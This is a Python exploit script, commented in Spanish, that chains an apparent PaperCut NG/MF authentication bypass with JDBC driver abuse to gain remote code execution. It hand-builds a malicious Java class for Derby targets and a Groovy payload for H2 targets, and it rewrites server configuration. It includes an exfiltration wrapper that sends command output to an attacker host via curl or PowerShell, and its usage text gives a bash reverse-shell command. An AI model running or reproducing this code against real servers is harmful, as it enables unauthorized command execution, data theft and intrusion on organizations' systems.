#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
PaperCut NG/MF Multi-Version RCE PoC
Chain: CVE-2026-81578 (Tapestry auth bypass) + CVE-2026-82078 (JDBC driver RCE)

Estrategia por versión:
  - 22.x - 25.x : Derby bootstrap .class (escrito en lib/, cargado vía Class.forName)
  - 26.x        : H2 INIT= SQL (ejecuta Groovy vía CREATE ALIAS + CALL)

Modo de uso:
  python3 Papercut_rce.py --url https://TARGET:9191 --check
  python3 Papercut_rce.py --url https://TARGET:9191 --cmd "id"
  python3 Papercut_rce.py --url https://TARGET:9191 --windows --cmd "whoami"
  python3 Papercut_rce.py --url https://TARGET:9191 --cmd "id" --exfil http://TU_IP:8000       #### para recibir el output del comando en base64 en nuestro servidor
  python3 Papercut_rce.py --url https://TARGET:9191 --cmd "bash -i >& /dev/tcp/TU_IP/4444 0>&1"
"""
import argparse
import base64
import random
import re
import string
import sys
import time

try:
    import requests
except ImportError:
    sys.exit("[!] pip install requests")

try:
    import urllib3
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
except ImportError:
    pass


# ===== Tabla de versiones parcheadas =====
FIXED_VERSIONS = {
    "MF": {24: (24, 1, 9, 76515), 25: (25, 0, 12, 76509), 26: (26, 0, 4, 76507)},
    "NG": {24: (24, 1, 9, 76516), 25: (25, 0, 12, 76510), 26: (26, 0, 4, 76508)},
}


def rand_alpha(n=8):
    return "".join(random.choices(string.ascii_lowercase, k=n))


def rand_alnum(n=16):
    return "".join(random.choices(string.ascii_letters + string.digits, k=n))


# ===== Fingerprint =====
def papercut_info(session, base_url, timeout=10):
    try:
        r = session.get(f"{base_url}/app", params={"service": "page/Error"},
                        timeout=timeout, verify=False, allow_redirects=False)
    except Exception as e:
        return {"status": "unreachable", "message": str(e)}
    if r.status_code != 200 or "<!-- Page: Error -->" not in r.text:
        return {"status": "not_found", "message": "No PaperCut Error page"}
    m = re.search(
        r"PaperCut (?P<product>NG|MF)\s+(?P<release>\d+\.\d+\.\d+)"
        r"(?:-[0-9A-Za-z-]+(?:\.[0-9A-Za-z-]+)*)?\s+\(Build\s+(?P<build>\d+)\)",
        r.text,
    )
    if not m:
        return {"status": "version_unknown"}
    release, build = m["release"], int(m["build"])
    rel = tuple(int(x) for x in release.split("."))
    return {
        "status": "ok", "product": m["product"], "release": release,
        "build": build, "major": rel[0], "version_tuple": rel + (build,),
    }


def is_patched(info):
    fixed = FIXED_VERSIONS.get(info["product"], {}).get(info["major"])
    if fixed is None:
        return False
    return info["version_tuple"] >= fixed


# ===== Bypass Tapestry =====
def home_page_reached(r):
    return r is not None and r.status_code == 200 and "<!-- Page: Home -->" in r.text


def complex_direct(session, base_url, page, path, data=None):
    url = f"{base_url}/app"
    params = {"service": f"direct/{rand_alpha()}/Home/{page}/{path}"}
    headers = {"Origin": base_url, "Referer": f"{base_url}/app"}
    return session.post(url, params=params, data=data, headers=headers,
                        timeout=20, verify=False)


def update_config_option(session, base_url, name, value):
    r1 = complex_direct(session, base_url, "ConfigEditor", "quickFindForm", {
        "sp": "S0", "Form0": "$TextField,doQuickFind,clear",
        "$TextField": name, "doQuickFind": "Go",
    })
    if not home_page_reached(r1):
        return False
    if name == "user-lookup.id-to-username-sql":
        data = {"sp": "S1",
                "Form1": "$TextField$0,$Submit,$Submit$0,$TextField$0$0,$Submit$1,$Submit$0$0",
                "$TextField$0": value, "$TextField$0$0": "USERNAME", "$Submit": "Update"}
    else:
        data = {"sp": "S1", "Form1": "$TextField$0,$Submit,$Submit$0",
                "$TextField$0": value, "$Submit": "Update"}
    r2 = complex_direct(session, base_url, "ConfigEditor", "$Form", data)
    return home_page_reached(r2)


def trigger_lookup(session, base_url, card_value):
    return complex_direct(session, base_url, "UserList", "$QuickFind.$Form", {
        "sp": "S0", "Form0": "$TextField,$Submit,$Submit$0",
        "$TextField": card_value, "$Submit": "Go",
    })


# ===== Generador .class puro (sin javac, sin Groovy) =====
def build_bootstrap_class(class_name, cmd, is_windows):
    shell = b"cmd.exe" if is_windows else b"/bin/sh"
    flag = b"/c" if is_windows else b"-c"
    name_b, cmd_b = class_name.encode(), cmd.encode()

    def u1(n): return bytes([n])
    def u2(n): return n.to_bytes(2, "big")
    def u4(n): return n.to_bytes(4, "big")
    def utf8(b): return u1(1) + u2(len(b)) + b

    cp  = utf8(name_b)                                       # 1
    cp += u1(7) + u2(1)                                      # 2  Class(this)
    cp += utf8(b"java/lang/Object")                          # 3
    cp += u1(7) + u2(3)                                      # 4  Class(super)
    cp += utf8(b"java/lang/Runtime")                         # 5
    cp += u1(7) + u2(5)                                      # 6  Class(Runtime)
    cp += utf8(b"getRuntime")                                # 7
    cp += utf8(b"()Ljava/lang/Runtime;")                     # 8
    cp += u1(12) + u2(7) + u2(8)                             # 9  NameAndType
    cp += u1(10) + u2(6) + u2(9)                             # 10 Methodref
    cp += utf8(b"exec")                                      # 11
    cp += utf8(b"([Ljava/lang/String;)Ljava/lang/Process;")  # 12
    cp += u1(12) + u2(11) + u2(12)                           # 13 NameAndType
    cp += u1(10) + u2(6) + u2(13)                            # 14 Methodref
    cp += utf8(b"java/lang/String")                          # 15
    cp += u1(7) + u2(15)                                     # 16 Class(String)
    cp += utf8(shell)                                        # 17 UTF8 shell
    cp += utf8(flag)                                         # 18 UTF8 flag
    cp += utf8(cmd_b)                                        # 19 UTF8 cmd
    cp += u1(8) + u2(17)                                     # 20 String shell
    cp += u1(8) + u2(18)                                     # 21 String flag
    cp += u1(8) + u2(19)                                     # 22 String cmd
    cp += utf8(b"<clinit>")                                  # 23
    cp += utf8(b"()V")                                       # 24
    cp += utf8(b"Code")                                      # 25

    code  = b"\xb8\x00\x0a"           # invokestatic #10 (Runtime.getRuntime)
    code += b"\x06"                   # iconst_3
    code += b"\xbd\x00\x10"           # anewarray #16 (String[3])
    code += b"\x59\x03\x12\x14\x53"   # dup, iconst_0, ldc #20, aastore
    code += b"\x59\x04\x12\x15\x53"   # dup, iconst_1, ldc #21, aastore
    code += b"\x59\x05\x12\x16\x53"   # dup, iconst_2, ldc #22, aastore
    code += b"\xb6\x00\x0e"           # invokevirtual #14 (exec)
    code += b"\x57"                   # pop
    code += b"\xb1"                   # return

    code_attr = u2(5) + u2(0) + u4(len(code)) + code + u2(0) + u2(0)
    method = u2(0x0008) + u2(23) + u2(24) + u2(1) + u2(25) + u4(len(code_attr)) + code_attr

    out  = b"\xca\xfe\xba\xbe" + u2(0) + u2(52) + u2(26) + cp
    out += u2(0x0021) + u2(2) + u2(4)     # access, this, super
    out += u2(0) + u2(0) + u2(1) + method + u2(0)  # interfaces, fields, methods, attrs
    return out


# ===== H2 helpers (v26) =====
def h2_groovy(cmd, is_windows):
    b64 = base64.b64encode(cmd.encode()).decode()
    arr = '["cmd.exe","/d","/s","/c",c]' if is_windows else '["/bin/sh","-c",c]'
    return (f'def c=new String(java.util.Base64.getDecoder().decode("{b64}"));'
            f'Runtime.getRuntime().exec({arr} as String[]);"ok"')


def h2_escape(s):
    return s.replace("\\", "\\\\").replace(";", "\\;")


def h2_statement(groovy_src):
    return ("CREATE ALIAS PCEXEC FOR 'groovy.util.Eval.me(java.lang.String)';"
            f"CALL PCEXEC('{groovy_src}')")


# ===== Exfiltración =====
def wrap_exfil(cmd, exfil_url, is_windows):
    from urllib.parse import urlparse
    p = urlparse(exfil_url)
    host, port = p.hostname, p.port or 80
    if is_windows:
        return (f'powershell -NoP -NonI -c "$o=(cmd /c {cmd}) 2>&1|Out-String;'
                f'iwr http://{host}:{port}/$([Convert]::ToBase64String('
                f'[Text.Encoding]::UTF8.GetBytes($o)))"')
    return (f'({cmd}) 2>&1 | base64 -w0 | xargs -I{{}} '
            f'curl -s "http://{host}:{port}/{{}}" >/dev/null 2>&1')


# ===== Estrategia Derby (v22-25) =====
def exploit_derby(session, base_url, cmd, is_windows):
    print("[*] Estrategia: Derby bootstrap .class (v22-25)")

    r = session.get(f"{base_url}/app", timeout=10, verify=False)
    if not home_page_reached(r):
        print("[-] Home no accesible"); return False
    print("[+] Home inicializado")

    bootstrap = rand_alpha(random.randint(8, 16))
    csv_path = f"tmp/{rand_alpha()}.csv"
    class_path = f"lib/{bootstrap}.class"
    print(f"[*] Generando {bootstrap}.class")
    try:
        class_bytes = build_bootstrap_class(bootstrap, cmd, is_windows)
    except Exception as e:
        print(f"[-] Error: {e}"); return False
    hex_blob = class_bytes.hex()
    print(f"[+] .class = {len(class_bytes)} bytes")

    export_sql = (f"CALL SYSCS_UTIL.SYSCS_EXPORT_QUERY_LOBS_TO_EXTFILE("
                  f"{{cardnumber}}, '{csv_path}', NULL, NULL, NULL, '{class_path}')")
    config = {
        "user-lookup.db-driver": "org.apache.derby.jdbc.EmbeddedDriver",
        "user-lookup.db-url": f"jdbc:derby:memory:{rand_alpha()};create=true",
        "user-lookup.id-to-username-sql": export_sql,
        "user-lookup.enabled": "Y",
    }
    for k, v in config.items():
        print(f"[*] Set {k}")
        if not update_config_option(session, base_url, k, v):
            print(f"[-] Fallo {k}"); return False

    print("[*] Trigger export")
    trigger_lookup(session, base_url, f"VALUES CAST(X'{hex_blob}' AS BLOB)")
    time.sleep(2)

    print("[*] Reset SQL + driver=bootstrap")
    if not update_config_option(session, base_url, "user-lookup.id-to-username-sql",
                                "VALUES CAST({cardnumber} AS VARCHAR(32672))"):
        print("[-] Fallo reset SQL"); return False
    if not update_config_option(session, base_url, "user-lookup.db-driver", bootstrap):
        print("[-] Fallo driver"); return False

    print("[*] Trigger final")
    trigger_lookup(session, base_url, rand_alnum())
    print(f"[+] Payload enviado (IOC: {class_path}, {csv_path})")
    return True


# ===== Estrategia H2 (v26) =====
def exploit_h2(session, base_url, cmd, is_windows):
    print("[*] Estrategia: H2 INIT (v26)")

    r = session.get(f"{base_url}/app", timeout=10, verify=False)
    if not home_page_reached(r):
        print("[-] Home no accesible"); return False
    print("[+] Home inicializado")

    groovy = h2_groovy(cmd, is_windows)
    url = f"jdbc:h2:mem:{rand_alpha()};INIT={h2_escape(h2_statement(groovy))}"

    if len(url) > 1024:
        print(f"[-] URL = {len(url)} chars > 1024. Acorta el comando.")
        return False
    print(f"[+] URL JDBC: {len(url)} chars")

    config = {
        "user-lookup.db-driver": "org.h2.Driver",
        "user-lookup.db-url": url,
        "user-lookup.id-to-username-sql": "VALUES CAST({cardnumber} AS VARCHAR(32672))",
        "user-lookup.enabled": "Y",
    }
    for k, v in config.items():
        print(f"[*] Set {k}")
        if not update_config_option(session, base_url, k, v):
            print(f"[-] Fallo {k}"); return False

    print("[*] Trigger final")
    trigger_lookup(session, base_url, rand_alnum())
    print("[+] Payload enviado")
    return True


def restore_config(session, base_url):
    print("[*] Restaurando config")
    factory = {
        "user-lookup.enabled": "N",
        "user-lookup.id-to-username-sql":
            "select user_name from users_table where card_number = {cardnumber}",
        "user-lookup.db-url": "",
        "user-lookup.db-driver": "",
    }
    for k, v in factory.items():
        try:
            ok = update_config_option(session, base_url, k, v)
            print(f"[{'✓' if ok else '✗'}] {k}")
        except Exception as e:
            print(f"[!] {k}: {e}")


def main():
    ap = argparse.ArgumentParser(
        description="PaperCut multi-version RCE (CVE-2026-81578 + CVE-2026-82078)")
    ap.add_argument("--url", required=True, help="https://target:9191")
    ap.add_argument("--cmd", help="Comando a ejecutar")
    ap.add_argument("--windows", action="store_true", help="Target Windows")
    ap.add_argument("--check", action="store_true", help="Solo detectar y salir")
    ap.add_argument("--strategy", choices=["auto", "derby", "h2"], default="auto")
    ap.add_argument("--exfil", help="URL para exfiltrar output")
    ap.add_argument("--no-restore", action="store_true")
    ap.add_argument("--force", action="store_true", help="Explotar aunque parezca parcheado")
    args = ap.parse_args()

    if not args.check and not args.cmd:
        ap.error("Falta --cmd (o usa --check)")

    base_url = args.url.rstrip("/")
    session = requests.Session()

    info = papercut_info(session, base_url)
    if info["status"] != "ok":
        print(f"[-] No PaperCut: {info.get('message', info['status'])}")
        sys.exit(1)
    print(f"[+] PaperCut {info['product']} {info['release']} (Build {info['build']})")

    # --- modo check ---
    if args.check:
        if info["major"] <= 23:
            print("[!] v22/23 EOL sin fix oficial -> VULNERABLE (no confirmado)")
            print("[+] Estrategia: DERBY")
        elif info["major"] > 26:
            print(f"[!] v{info['major']} > 26 -> probablemente PARCHEADO")
        elif is_patched(info):
            fixed = FIXED_VERSIONS[info["product"]][info["major"]]
            print(f"[+] PARCHEADO (>= {'.'.join(map(str, fixed))})")
        else:
            fixed = FIXED_VERSIONS[info["product"]][info["major"]]
            print(f"[!] VULNERABLE (< {'.'.join(map(str, fixed))})")
            strat = "h2" if info["major"] >= 26 else "derby"
            print(f"[+] Estrategia: {strat.upper()}")
        sys.exit(0)

    # --- verificar parcheo ---
    if info["major"] > 26 and not args.force:
        print(f"[-] v{info['major']} > 26 probablemente parcheado. Usa --force")
        sys.exit(1)
    if is_patched(info) and not args.force:
        print(f"[-] Parcheado: {info['version_tuple']} >= "
              f"{FIXED_VERSIONS[info['product']][info['major']]}")
        print("[!] Usa --force para intentar igual")
        sys.exit(1)

    # --- elegir estrategia ---
    strategy = args.strategy
    if strategy == "auto":
        strategy = "h2" if info["major"] >= 26 else "derby"
    print(f"[*] Estrategia: {strategy.upper()}")

    cmd = args.cmd
    if args.exfil:
        cmd = wrap_exfil(args.cmd, args.exfil, args.windows)
        print(f"[*] Exfil -> {args.exfil}")

    ok = False
    try:
        if strategy == "h2":
            ok = exploit_h2(session, base_url, cmd, args.windows)
        else:
            ok = exploit_derby(session, base_url, cmd, args.windows)
    except KeyboardInterrupt:
        print("\n[!] Ctrl+C")
    except Exception as e:
        print(f"[-] Excepción: {e}")
        import traceback; traceback.print_exc()
    finally:
        if not args.no_restore:
            restore_config(session, base_url)

    sys.exit(0 if ok else 1)


if __name__ == "__main__":
    main()
